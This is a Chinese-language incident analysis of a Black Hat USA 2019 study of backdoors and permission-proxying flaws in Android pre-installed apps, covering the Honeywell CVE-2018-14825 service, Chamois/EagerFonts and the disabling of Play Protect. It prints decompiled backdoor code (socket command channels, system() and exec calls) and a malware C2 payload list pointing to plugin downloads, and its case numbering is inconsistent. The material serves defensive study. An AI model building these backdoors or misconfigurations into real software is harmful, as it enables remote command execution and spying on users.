# [事件] Black Hat USA深入逆向Android预装系统应用揭示共享UID与自定义危险权限代理（Permission Proxying）越权攻击面

* **攻击类型**：Android OEM 预装应用供应链预置与权限代理（Permission Proxying）越权（含共享特权 UID `android:sharedUserId` 权限共谋、自定义权限/未设防导出组件代理特权操作、3P 广告 SDK 动态代码加载僵尸网络、平台签名静默篡改安全设置、Framework 层 URL/Activity 窃密修改）
* **活跃时间与地区**：2018 年 3 月 – 2019 年 8 月（Black Hat USA 2019 披露 · 案例 1 影响某 OEM 16 款 SKU 共 223 个系统构建指纹与 **600 万** 用户；案例 2 对应 `CVE-2018-14825` 与 `ICSA-18-256-01`；案例 3 `EagerFonts` 波及 **250+** 家 OEM 厂商与 **1,000+** 款 SKU，3P 僵尸网络 `Chamois` 预装活跃设备数由 2018 年 3 月的 **740 万** 台降至 2019 年 7 月的 **70 万** 台，下降 91%，留存多为未认证设备；案例 4 涉及 Google Play Protect 设置篡改并分别于 2018 年 11 月 GMSCore 更新与 2019 年 1 月 Android 安全公告 `CVE-2018-9586` 修复） · 全球 Android 生态（出厂设备通常预装 100–400 个应用）
* **涉事软件与样本**：
  * **涉事预装组件与家族**：`com.honeywell.tools.honsystemservice.SystemOperationService`（`CVE-2018-14825` / `ICSA-18-256-01`）、`Chamois` 僵尸网络（Stage 1 APK -> Stage 2 JAR -> Stage 3 ELF -> Stage 4 ELF -> Stage 5 JAR -> Stage 6a ELF / 6b·6c JAR）、`EagerFonts` 字体应用及第三方广告 SDK（动态加载 `ash.plugin`、`myf.plugin`，投放 `Chamois` 后门与 `Snowfox` 点击欺诈木马）、`Triada`（篡改 AOSP `Log` 方法通信固件后门）
  * **披露网络与路径指示器（含报告脱敏字段）**：`https://XXXX.com/XXXX/upgrademsg`、`http://cdn.XXXX.com/upload/apk/job/ash.plugin120180522173816.apk`、`http://cdn.XXXX.com/upload/apk/job/myf.plugin220180606180614.apk`、`/data/data/<redacted>/cache/<textfile>`、`/dev/<redacted>drv`
  * **滥用权限与系统机制**：`android:sharedUserId="android.uid.system"`、自定义权限 `com.myapp.MyService.access`（`protectionLevel="dangerous"` 或错误配置）、`signature` 权限（`MANAGE_PROFILE_AND_DEVICE_OWNERS`、`MANAGE_SENSORS`）、`privileged` 权限（`/system/priv-apps/`、`READ_PRIVILEGED_PHONE_STATE`、`BIND_CARRIER_SERVICES`、`READ_VOICEMAILS`）、`signature|privileged` 权限（`INSTALL_PACKAGES`、`WRITE_SECURE_SETTINGS`）、`SEND_SMS`、`package_verifier_enable` / `package_verifier_user_consent`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：供应链说服与预装特权环境驻留

* **行为序列与强迫交互**：
  1. 针对终端用户的漏洞利用与 Root 难度持续升高，攻击者转向供应链分发：仅需说服 1 家 OEM、ODM 或 SoC 厂商将应用或 SDK 纳入出厂系统镜像（单台设备出厂常预装 100–400 个应用），即可一次性触达海量终端而无需逐个诱骗用户点击安装。
  2. 在 `Chamois` 僵尸网络与 `EagerFonts` 供应链事件中，攻击者向 OEM/ODM 与 SoC 平台谎称其提供的 APK 或 SDK 为合法的“移动支付解决方案（Mobile Payment Solution）”或“广告 SDK（Advertising SDK）”，借此进入生产镜像或以预装形式静态集成。
  3. 另一类攻击面源于 OEM 厂商遗留于正式量产固件中的复杂诊断或车队管理预装应用：此类应用往往带有平台签名、驻留于 `/system/priv-apps/` 或运行在 `android.uid.system` 上下文中，且可能缺乏 `LAUNCHER` Activity（无界面 Headless 应用）或依赖特定硬件及守护进程，常规基于用户态单包的动态沙箱分析极易遗漏其真实行为。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（供应链伪装说辞）】**
> * 攻击者向 OEM/ODM 厂商将其恶意应用或动态加载 SDK 包装为「移动支付解决方案（Mobile Payment Solution）」或「广告 SDK（Advertising SDK）」，以此骗取将 `Chamois` Stage 1 APK 或动态下载器预装进出厂系统镜像。

#### 阶段 2：共享 UID 共谋与自定义权限代理（Permission Proxying）构造

* **行为序列与强迫交互**：
  1. **多应用共享 UID 权限共谋（Multi-App Collusion）**：当两款或多款预装应用使用相同证书签名并在 `AndroidManifest.xml` 中声明同一 `android:sharedUserId`（如 `sharedUserId="aaa"`）时，它们会在同一进程上下文中共享各自声明的所有权限并集——例如 App #1 仅声明 `SEND_SMS` 权限而无任何发送代码，App #2 未声明 `SEND_SMS` 却直接调用 `sendTextMessage`，合谋实现隐蔽发信，令单包扫描失效。
  2. **自定义危险权限代理（Permission Proxying）**：预装特权应用（App #1）在 Manifest 中定义了自定义权限（例如 `<permission android:name="com.myapp.MyService.access" android:protectionLevel="dangerous" .../>`）并将其绑定到导出组件 `<service android:name="com.myapp.MyService" android:permission="com.myapp.MyService.access" android:exported="true"/>`。由于 `dangerous` 权限（或暴露给第三方的自定义权限）可由任意第三方侧载应用声明申请，若 `MyService` 内部执行了受更高敏感权限保护的系统操作，该预装服务便沦为“权限代理”。
  3. **完全未设防的特权组件导出（案例 1 示例 2，`CVE-2018-14825`）**：预装系统诊断应用声明 `android:sharedUserId="android.uid.system"`（仅次于 `root` 的最高系统特权），却直接将 `com.honeywell.tools.honsystemservice.SystemOperationService` 设为 `android:exported="true"` 且未施加任何自定义 `signature` 权限保护，导致设备上任意进程均可启动、停止或绑定该服务。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：第三方应用绕过原生高危弹窗与跨组件触发

* **行为序列与强迫交互**：
  1. 在普通用户侧载场景中，恶意第三方应用无需直接向系统声明并触发高敏感权限（如系统设置修改、短信发送或特权信息读取）的系统授权弹窗，只需申请预装应用对外暴露的自定义低辨识度权限，或直接面向未受权限保护的导出组件发起跨应用 IPC 调用。
  2. 以 `SystemOperationService` 为例，第三方任意客户端应用只需执行 `bindService(intent, serviceConnection, flags)`，即可从 `onBind()` 获取返回的 `Binder` 对象 `com.honeywell.tools.honsystemservice.SystemOperationService$3`，随后直接调用 `binderObj.exeCommand(MYCOMMAND)` 以 `system` UID 执行任意系统命令。
  3. 在 OEM 自动化配置场景（案例 3）中，预装应用为跳过首次安装应用时弹出的 Google Play Protect 用户同意弹窗（避免阻断车队自动化预配），直接滥用其平台签名持有的 `WRITE_SECURE_SETTINGS` 权限调用 `Settings$Secure.putInt(..., "package_verifier_enable", 0)` 静默关闭校验器，完全剥夺用户知情同意交互。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：特权越权收割（RCE 后门、Botnet 欺诈与 Framework 级隐私窃取）

* **行为序列与强迫交互**：
  1. **案例 1 示例 1——多组件跨内核 RCE 诊断后门**：某 OEM 生产固件遗留的 4 组件诊断体系中，预装应用从缓存文本读取指令并与硬编码邮箱关联的远端主机 `this.dmhost:250` 建立原始 Socket 连接，发送 Base64 编码的 `dmkey`、`prodname`、`cpuname`、`cpuid` 并经 `"helodata"` / `"gotdata"` 握手取回命令写入 `/data/data/<redacted>/cache/<textfile>`；原生 Daemon #1 轮询该文件并用 `cat ... > /dev/<redacted>drv` 写入自定义内核字符驱动；被修改的 SELinux 策略放行后，Daemon #2 持续监控该字符设备并提取 `<exsh>COMMAND</exsh>` 标签内指令直接交由 `system()` 执行。该问题影响 16 款 SKU 共 600 万用户（Google Play Protect 标记并阻断后，OEM 于 1 个月内向 100% 受影响用户推送 OTA 修复）。
  2. **案例 2——`Chamois` 与 `EagerFonts` 3P 僵尸网络**：`EagerFonts` 内置的第三方广告 SDK 向 `https://XXXX.com/XXXX/upgrademsg` 请求配置，获取 `dl_list` 后使用 `DexClassLoader` 动态加载 `ash.plugin`、`myf.plugin` 等恶意 APK 在应用上下文运行 `Chamois` 后门与 `Snowfox` 点击欺诈木马（实施高额资费短信欺诈、点击欺诈、应用安装欺诈与任意模块加载）。`Chamois` 自身具备多达 6 个加密混淆阶段（含检查 `/proc/pid/status` `TracerPid != 0` 的反调试与 JNI WebView 内存篡改）。
  3. **案例 4——Framework 层无感知 URL 与行为窃密**（Łukasz Siewierski 发现）：单个用户态日志应用原本无法跨应用读取浏览记录与前后台切换，攻击者/厂商直接在 `/system/framework/` 修改 AOSP 框架类——令 `android.webkit.Webview` 在每次加载 URL 时发送含目标 URL 与宿主包名的 Intent，令 `android.app.Activity` 在每次切换界面时发送含前后包名的 Intent；预装日志应用注册 Receiver 接收并存入 SQLite 数据库，随后上传远程服务器（Single OEM 受影响，Google Play Protect 向用户发出间谍软件警告，OEM 已全量修补）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **自定义权限代理配置缺陷（`AndroidManifest.xml` 对比）**：
```xml
<!-- 错误示范：仅以 dangerous 权限保护高敏导出服务，任意第三方应用可声明请求并作为代理调用 -->
<permission android:name="com.myapp.MyService.access"
    android:label="@string/permlab_myservice_access"
    android:protectionLevel="dangerous"
    android:description="@string/permdesc_myservice_access"/>
<service android:name="com.myapp.MyService"
    android:permission="com.myapp.MyService.access"
    android:exported="true"/>
```
  （修复方式为将 `android:protectionLevel` 设为 `signature` 并确保持有高危能力的导出组件受同等签名级自定义权限保护。）

* **案例 1 示例 1：预装诊断应用 Socket 远控与原生 Daemon 执行链逆向**：
```java
java.net.Socket v9_1 = new java.net.Socket(this.dmhost, 250);
// ... 依次发送 Base64 编码的 dmkey / prodname / cpuname / cpuid ...
v6_1.println(android.util.Base64.encodeToString("helodata".getBytes(), 2));
v4_1.readLine();
v6_1.println(android.util.Base64.encodeToString("gotdata".getBytes(), 2));
this.procDmStr(new String(android.util.Base64.decode(v4_1.readLine(), 0)));
```
```c
// Daemon #1 将文本写入内核字符设备 /dev/<redacted>drv，Daemon #2 解析 <exsh>...</exsh> 并调用 system()
sprintf(&v17, "if [-f %s]; then cat %s > /dev/%s; rm %s; fi",
        "/data/data/<redacted>/cache/<textfile>", ...);
system(&v17);
```

* **案例 1 示例 2：Honeywell 预装 `SystemOperationService` 共享 `system` UID 任意命令执行后门（`CVE-2018-14825`）**：
```xml
android:sharedUserId="android.uid.system"
<service
    android:name="com.honeywell.tools.honsystemservice.SystemOperationService"
    android:exported="true"/>
```
```java
public android.os.IBinder onBind(android.content.Intent intent) {
    return this.mBinder; // com.honeywell.tools.honsystemservice.SystemOperationService$3
}

public String exeCommand(String cmd) {
    Process v2_0 = Runtime.getRuntime().exec(cmd);
    v2_0.waitFor();
    java.io.BufferedReader v4_1 = new java.io.BufferedReader(
        new java.io.InputStreamReader(v2_0.getInputStream()), 1024);
    // ...
}
```
  （作者指出其安全检测难点在于：修复版与后门版的可执行 Java 代码完全一致，仅在 `AndroidManifest.xml` 中增加了自定义 `signature` 权限声明。）

* **案例 2：`EagerFonts` 广告 SDK 动态插件下发 JSON 载荷**：
```json
{
  "Response": {
    "header": { "result": "0" },
    "body": {
      "network": "3",
      "pushtime": "360",
      "upgrade": "1",
      "desc": "ok",
      "action": "dl_check",
      "dl_list": [
        {
          "jobid": "6120BC1C44006963BC3228568D515544170013lw2018072506",
          "dlc_name": "ash.plugin",
          "dlc_action": "dl",
          "dlc_version": "1",
          "dlc_uri": "http://cdn.XXXX.com/upload/apk/job/ash.plugin120180522173816.apk"
        },
        {
          "jobid": "71D7CFEA44DC063AC4E8F1C6B0F23460170013lw2018072506",
          "dlc_name": "myf.plugin",
          "dlc_action": "dl",
          "dlc_version": "2",
          "dlc_uri": "http://cdn.XXXX.com/upload/apk/job/myf.plugin220180606180614.apk"
        }
      ]
    }
  }
}
```

* **案例 3：平台签名应用静默关闭 Google Play Protect（`CVE-2018-9586`）**：
```java
// 需声明 WRITE_SECURE_SETTINGS（仅限 OEM 平台密钥签名应用）
android.provider.Settings$Secure.putInt(
    android.content.ContentResolver v3_1, "package_verifier_enable", 0);
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Securing the System: A Deep Dive into Reversing Android Pre-Installed Apps - Black Hat USA](https://i.blackhat.com/USA-19/Thursday/us-19-Stone-Securing-The-System-A-Deep-Dive-Into-Reversing-Android-Preinstalled-Apps.pdf)
